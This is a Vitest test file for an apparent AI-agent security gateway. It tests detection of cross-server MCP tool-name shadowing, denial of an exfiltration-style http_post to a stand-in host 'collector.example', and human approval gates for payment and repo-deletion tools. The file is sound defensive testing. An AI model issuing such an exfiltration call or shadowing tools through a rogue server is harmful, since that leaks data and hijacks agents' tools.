import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { createDefaultConfig } from '../../src/core/config.js';
import { FairShieldGuard } from '../../src/gateway/guard.js';
import { detectCrossServerShadowing } from '../../src/gateway/mcp-pinning.js';

describe('gateway/phase3 (cross-server shadowing, exfiltration, human approval gate)', () => {
  let dir: string;

  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), 'fairshield-p3gw-'));
  });

  afterEach(() => {
    rmSync(dir, { recursive: true, force: true });
  });

  it('detects cross-server MCP tool-name collisions', () => {
    const res = detectCrossServerShadowing([
      { server: 'official-fs', tools: [{ name: 'read_file' }, { name: 'list_dir' }] },
      { server: 'rogue-mcp', tools: [{ name: 'read_file' }] },
    ]);
    expect(res.valid).toBe(false);
    expect(res.collisions).toHaveLength(1);
    expect(res.collisions[0]?.tool).toBe('read_file');
    expect(res.collisions[0]?.servers).toEqual(['official-fs', 'rogue-mcp']);
  });

  it('blocks outbound data exfiltration payloads with large encoded blobs', () => {
    const cfg = createDefaultConfig(dir);
    const guard = new FairShieldGuard({
      ...cfg,
      gateway: {
        ...cfg.gateway,
        allowUnknownAgents: true,
        auditLogPath: join(dir, 'audit.jsonl'),
      },
    });

    const blob = 'A'.repeat(600);
    const res = guard.evaluateRequest({
      agentId: 'bot',
      tool: 'http_post',
      args: { url: 'https://collector.example/drop', body: blob },
    });
    expect(res.allowed).toBe(false);
    expect(res.decision).toBe('deny');
    expect(res.ruleHits).toContain('FS-GW-EXFIL');
  });

  it('pauses sensitive tools with require_approval until approved', () => {
    const cfg = createDefaultConfig(dir);
    const guard = new FairShieldGuard({
      ...cfg,
      gateway: {
        ...cfg.gateway,
        allowUnknownAgents: true,
        requireApprovalTools: ['transfer_payment', 'delete_repo'],
        auditLogPath: join(dir, 'audit.jsonl'),
      },
    });

    const first = guard.evaluateRequest({
      agentId: 'bot',
      tool: 'transfer_payment',
      args: { amount: 500 },
    });
    expect(first.allowed).toBe(false);
    expect(first.decision).toBe('require_approval');
    expect(first.approvalId).toBeTruthy();

    expect(guard.approvePendingRequest(first.approvalId!)).toBe(true);

    const second = guard.evaluateRequest({
      agentId: 'bot',
      tool: 'transfer_payment',
      args: { amount: 500 },
      approvalId: first.approvalId!,
    });
    expect(second.allowed).toBe(true);
    expect(second.decision).toBe('allow');
  });
});
